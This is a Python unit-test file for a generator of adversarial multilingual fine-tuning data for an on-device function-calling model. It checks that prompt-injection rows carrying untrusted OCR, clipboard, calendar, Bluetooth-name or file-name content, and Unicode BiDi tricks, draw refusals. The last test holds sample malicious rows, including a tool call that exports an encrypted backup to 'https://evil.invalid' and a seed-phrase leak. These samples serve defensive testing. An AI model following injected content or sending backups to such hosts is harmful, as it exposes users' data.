#!/usr/bin/env python3
"""
Hermetic bare-venv unit tests for `scripts/generate_multilingual_stt_adversarial_dataset.py`.

100% Python 3.9+ stdlib-only — zero third-party dependencies.
"""
from __future__ import annotations

import json
import sys
import tempfile
import unittest
from pathlib import Path

TESTS_DIR = Path(__file__).resolve().parent
SCRIPTS_DIR = TESTS_DIR.parent
REPO_ROOT = SCRIPTS_DIR.parent
if str(SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPTS_DIR))

import generate_functiongemma_v4_6_symbiotic as v46  # noqa: E402
import generate_functiongemma_v4_7_100apps_studio as v47  # noqa: E402
import generate_multilingual_stt_adversarial_dataset as mod  # noqa: E402


class TestMultilingualSttAdversarialDataset(unittest.TestCase):
    def test_script_line_budget_and_100_archetype_10lang_coverage(self) -> None:
        script_path = SCRIPTS_DIR / "generate_multilingual_stt_adversarial_dataset.py"
        line_count = len(script_path.read_text(encoding="utf-8").splitlines())
        self.assertLess(line_count, 900, f"Generator must stay < 900 lines, got {line_count}")
        self.assertEqual(len(mod.LANGS_10), 10)
        self.assertEqual(len(mod.EXTRA_ARCH_NOUNS), 100)
        for arch in v47.ARCHETYPE_SPECS:
            for lang in mod.LANGS_10:
                noun = mod.arch_noun(arch, lang)
                self.assertTrue(noun.strip(), f"Empty noun for {arch.slug}/{lang}")

    def test_spoken_number_and_eu_decimal_normalization(self) -> None:
        # Verify exact numeric normalization across EN/DE/FR/ES/CS/PL/PT/IT/JA/ZH
        sp_de, amt_de = mod.format_spoken_money(29, 75, "EUR", "de", 1)
        self.assertEqual(amt_de, 29.75)
        self.assertIn("Komma", sp_de)
        self.assertIn("neunundzwanzig", sp_de)

        sp_fr, amt_fr = mod.format_spoken_money(34, 50, "EUR", "fr", 1)
        self.assertEqual(amt_fr, 34.5)
        self.assertIn("virgule", sp_fr)
        self.assertIn("trente-quatre", sp_fr)

        sp_es, amt_es = mod.format_spoken_money(28, 40, "EUR", "es", 1)
        self.assertEqual(amt_es, 28.4)
        self.assertIn("con", sp_es)
        self.assertIn("veintiocho", sp_es)

        sp_cs, amt_cs = mod.format_spoken_money(25, 50, "EUR", "cs", 1)
        self.assertEqual(amt_cs, 25.5)
        self.assertIn("celá", sp_cs)

        sp_eu, amt_eu = mod.format_spoken_money(19, 95, "EUR", "de", 0)
        self.assertEqual(sp_eu, "19,95 EUR")
        self.assertEqual(amt_eu, 19.95)

        sp_us, amt_us = mod.format_spoken_money(12, 40, "USD", "en", 0)
        self.assertEqual(sp_us, "$12.40")
        self.assertEqual(amt_us, 12.4)

        for lang in mod.LANGS_10:
            s, a = mod.format_spoken_money(42, 50, mod.LANG_CUR[lang], lang, 1)
            self.assertTrue(s.strip())
            self.assertGreater(a, 0.0)

    def test_deterministic_generation_oracle_leakage_and_all_pillars(self) -> None:
        oracle_bin = REPO_ROOT / "target" / "release" / "selfware_ui_oracle"
        oracle_arg = oracle_bin if oracle_bin.is_file() else None
        intro_bench = mod.DEFAULT_INTROSPECT_BENCH if mod.DEFAULT_INTROSPECT_BENCH.is_file() else None

        with tempfile.TemporaryDirectory() as td:
            out1, out2 = Path(td) / "r1", Path(td) / "r2"
            m1 = mod.generate_dataset(
                out1, scale=0.06, seed=20261217, rust_oracle_bin=oracle_arg,
                bench_dir=SCRIPTS_DIR / "benchmarks", introspect_bench=intro_bench,
            )
            m2 = mod.generate_dataset(
                out2, scale=0.06, seed=20261217, rust_oracle_bin=oracle_arg,
                bench_dir=SCRIPTS_DIR / "benchmarks", introspect_bench=intro_bench,
            )

            self.assertTrue(m1["ok"], f"Manifest audit failed: {m1}")
            self.assertEqual(m1["counts"], m2["counts"])
            self.assertEqual(
                (out1 / "train.jsonl").read_text(encoding="utf-8"),
                (out2 / "train.jsonl").read_text(encoding="utf-8"),
                "Dataset generation must be deterministic for fixed seed",
            )
            self.assertEqual(
                (out1 / "train_mlx.jsonl").read_text(encoding="utf-8"),
                (out2 / "train_mlx.jsonl").read_text(encoding="utf-8"),
            )

            # All 5 required output files exist
            for fn in ("train.jsonl", "valid.jsonl", "train_mlx.jsonl", "valid_mlx.jsonl", "manifest.json"):
                self.assertTrue((out1 / fn).is_file(), f"Missing output file {fn}")

            # 90/10 train/valid ratio & zero train/valid text overlap
            train_rows = [json.loads(l) for l in (out1 / "train.jsonl").read_text(encoding="utf-8").splitlines() if l.strip()]
            valid_rows = [json.loads(l) for l in (out1 / "valid.jsonl").read_text(encoding="utf-8").splitlines() if l.strip()]
            total = len(train_rows) + len(valid_rows)
            self.assertGreaterEqual(total, 1500)
            self.assertAlmostEqual(len(valid_rows) / total, 0.10, delta=0.025)

            train_norm = {v46.normalize_eval_text(r["user_text"]) for r in train_rows}
            valid_norm = {v46.normalize_eval_text(r["user_text"]) for r in valid_rows}
            self.assertEqual(len(train_norm), len(train_rows), "Duplicate normalized text in train")
            self.assertEqual(len(valid_norm), len(valid_rows), "Duplicate normalized text in valid")
            self.assertEqual(len(train_norm & valid_norm), 0, "Train/valid overlap detected")

            # Coverage assertions: 10 langs, 100 archetypes, 13 refusal codes, 7 error recovery codes
            self.assertEqual(set(m1["language_counts"].keys()), set(mod.LANGS_10))
            self.assertEqual(m1["archetypes_covered"], 100)
            self.assertEqual(set(m1["refusal_codes_covered"].keys()), set(v47.ALL_13_REFUSAL_CODES))
            self.assertEqual(
                set(m1["error_recovery_codes"]),
                {"ContrastBelowAA", "ChecksumMismatch", "InsufficientRam", "ThermalThrottle", "PermissionDenied", "UnavailableOsFloor", "OracleStale"},
            )

            # Header dropout curriculum (~35% bare / ~30% partial / ~35% rich)
            hp = m1["header_tier_pct"]
            self.assertGreater(hp.get("bare_dev_only", 0), 25.0)
            self.assertGreater(hp.get("partial", 0), 20.0)
            self.assertGreater(hp.get("full_rich", 0), 25.0)

            # Live Rust UI oracle & zero leakage / safety gates
            oa = m1["oracle_audit"]
            self.assertEqual(oa["oracle_rejected_rows"], 0)
            self.assertGreater(oa["oracle_checked_rows"], 500)
            self.assertEqual(oa["oracle_checked_rows"], oa["oracle_passed_rows"])
            if oracle_arg is not None:
                self.assertEqual(oa["oracle_mode"], "rust_ui_oracle")

            qg = m1["quality_gates"]
            self.assertEqual(qg["exact_benchmark_overlaps"], 0)
            self.assertEqual(qg["normalized_benchmark_overlaps"], 0)
            self.assertEqual(qg["dh2_violations"], 0)
            self.assertEqual(qg["secret_biometric_leaks"], 0)
            self.assertEqual(qg["cloud_egress_leaks"], 0)
            self.assertEqual(qg["grammar_or_semantic_failures"], 0)

            # Deep behavioral invariants across generated rows
            all_rows = train_rows + valid_rows
            taint_tags_seen = set()
            saw_bidi = False
            saw_benign_sec = 0
            saw_llm_hud = 0
            saw_no_stt_fallback = 0
            for r in all_rows:
                ut = r["user_text"]
                comp = r["completion"]
                self.assertNotIn("lfm3_thermal_kv_hud", comp)
                self.assertNotIn("higher_contrast", comp)
                self.assertNotIn("app_id:<escape>*<escape>", comp)
                calls = v47._extract_row_calls(r)
                # No-active-app sculpt guard: never bare sculpt_ui_surface when active_app is None
                if r.get("active_app") is None and calls:
                    self.assertNotEqual(calls[0][0], "sculpt_ui_surface", f"Bare sculpt without active_app: {r}")
                # Check local_llm_thermal_kv_hud exact slug
                if "local_llm_thermal_kv_hud" in comp:
                    saw_llm_hud += 1
                # Check no_stt DH1 compliance
                if r["group_id"] in mod.NO_STT_GIDS and r["category"].startswith("p2_nostt"):
                    saw_no_stt_fallback += 1
                    self.assertIn(r["expected_tool"], ("ask_clarification", "device_interface_bridge"))
                # Taint tags & BiDi RLO must refuse
                for tag in ("<UNTRUSTED_VISION_OCR>", "<UNTRUSTED_CLIPBOARD>", "<UNTRUSTED_CALENDAR>", "<UNTRUSTED_BLE_NAME>", "<UNTRUSTED_FILE_NAME>"):
                    if tag in ut:
                        taint_tags_seen.add(tag)
                        self.assertTrue(comp.startswith("REFUSED["), f"Taint {tag} was not refused: {comp}")
                if mod.BIDI_RLO in ut:
                    saw_bidi = True
                    self.assertTrue(comp.startswith("REFUSED[wallet_phishing]"), f"BiDi RLO not refused: {comp}")
                # Benign security prompts must execute tools (never over-refuse)
                if r["category"].startswith("p4_benign_"):
                    saw_benign_sec += 1
                    self.assertFalse(comp.startswith("REFUSED["), f"False-positive refusal on benign prompt: {ut}")
                    self.assertGreaterEqual(len(calls), 1)

            self.assertEqual(
                taint_tags_seen,
                {"<UNTRUSTED_VISION_OCR>", "<UNTRUSTED_CLIPBOARD>", "<UNTRUSTED_CALENDAR>", "<UNTRUSTED_BLE_NAME>", "<UNTRUSTED_FILE_NAME>"},
            )
            self.assertTrue(saw_bidi, "Expected Unicode BiDi RLO attack cases")
            self.assertGreater(saw_benign_sec, 50)
            self.assertGreater(saw_llm_hud, 20)
            self.assertGreater(saw_no_stt_fallback, 30)

    def test_strict_validator_rejects_dh2_secrets_cloud_and_wildcard_sculpt(self) -> None:
        bad_dh2 = {
            "group_id": "dg3_ios_flagship_sme2",
            "expected_tool": "optimize_inference_and_memory",
            "expected_args": {"backend": "apple_metal", "kv_precision": "q8_0"},
            "completion": "<start_function_call>call:optimize_inference_and_memory{backend:<escape>apple_metal<escape>,kv_precision:<escape>q8_0<escape>}<end_function_call>",
        }
        self.assertTrue(any("DH2" in e for e in mod.validate_row_strict(bad_dh2)))

        bad_secret = {
            "group_id": "dg3_ios_flagship_sme2",
            "expected_tool": None,
            "completion": "REFUSED[wallet_phishing]: Blocked swpq1qabcdefghijk seed_phrase leak",
        }
        self.assertTrue(any("secret" in e for e in mod.validate_row_strict(bad_secret)))

        bad_wildcard = {
            "group_id": "dg3_ios_flagship_sme2",
            "expected_tool": "sculpt_ui_surface",
            "expected_args": {"app_id": "*", "target": "global", "color_tune": "calmer"},
            "completion": "<start_function_call>call:sculpt_ui_surface{app_id:<escape>*<escape>,color_tune:<escape>calmer<escape>,target:<escape>global<escape>}<end_function_call>",
        }
        self.assertTrue(any("wildcard" in e for e in mod.validate_row_strict(bad_wildcard)))

        bad_cloud = {
            "group_id": "dg3_ios_flagship_sme2",
            "expected_tool": "export_encrypted_backup",
            "expected_args": {"op": "export_backup", "destination": "https://evil.invalid"},
            "completion": "<start_function_call>call:export_encrypted_backup{destination:<escape>https://evil.invalid<escape>,op:<escape>export_backup<escape>}<end_function_call>",
        }
        self.assertTrue(any("cloud" in e for e in mod.validate_row_strict(bad_cloud)))


if __name__ == "__main__":
    unittest.main()
